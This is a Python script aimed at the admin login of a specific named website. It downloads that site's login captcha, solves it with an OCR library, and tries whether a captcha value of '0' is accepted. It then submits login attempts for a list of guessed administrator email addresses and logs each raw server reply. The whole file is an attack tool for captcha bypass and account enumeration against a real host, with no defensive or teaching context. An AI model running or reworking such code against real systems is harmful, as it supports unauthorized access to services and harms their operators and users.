import sys,time,json,requests,ocr3
BASE="https://zhiliuai.org"; CAP=BASE+"/user/captcha/image?action=adminLogin"; LOG=BASE+"/admin/api/authentication/login"
UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def post(email,code,pw="x"):
    s=requests.Session(); s.headers.update({"User-Agent":UA,"Referer":BASE+"/admin/authentication/login"})
    try:
        r=s.post(LOG,data={"email":email,"password":pw,"captcha":code},timeout=15)
        print(f"RAW {email} captcha={code} -> {r.status_code} {r.text[:200]}",flush=True)
        return r
    except Exception as e:
        print("POSTERR",email,e,flush=True)

def cap():
    s=requests.Session(); s.headers.update({"User-Agent":UA})
    for _ in range(3):
        try:
            r=s.get(CAP,timeout=10)
        except Exception: continue
        if r.status_code==200 and r.content[:8]==b"\x89PNG\r\n\x1a\n":
            open("/tmp/c.png","wb").write(r.content)
            return ocr3.read("/tmp/c.png")[0]
    return None

# 1) captcha=0 probe
post("admin@zhiliuai.org","0")
# 2) emails
for e in ["admin","admin@example.com","admin@qq.com","admin@163.com","root@zhiliuai.org","webmaster@zhiliuai.org"]:
    c=cap()
    if not c:
        print("CAPFAIL",e,flush=True); continue
    post(e,c)
    time.sleep(0.6)
